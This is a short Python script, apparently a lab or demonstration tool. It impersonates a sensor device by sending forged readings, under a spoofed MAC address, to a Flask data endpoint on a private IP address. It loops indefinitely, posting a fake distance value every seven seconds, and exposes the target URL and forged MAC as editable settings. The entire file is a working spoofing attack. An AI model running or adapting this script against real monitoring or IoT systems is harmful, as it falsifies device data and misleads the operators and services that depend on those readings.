import requests
import time
import json

# --- CONFIGURATION: EDIT THESE TWO LINES ---
FLASK_URL = "http://10.28.30.168:5000/data"
SPOOFED_MAC = "48:E7:29:6D:2D:1B"
# ---

print(f"Starting spoofer. Sending data to {FLASK_URL}")

try:
    while True:
        payload = {"device_mac": SPOOFED_MAC, "distance_cm": 99.9}
        try:
            response = requests.post(FLASK_URL, json=payload, timeout=5)
            print(f"Sent spoofed data: {json.dumps(payload)}. Server responded with: {response.status_code}")
        except requests.exceptions.RequestException as e:
            print(f"Error sending data: {e}")
        time.sleep(7)
except KeyboardInterrupt:
    print("\nSpoofing stopped.")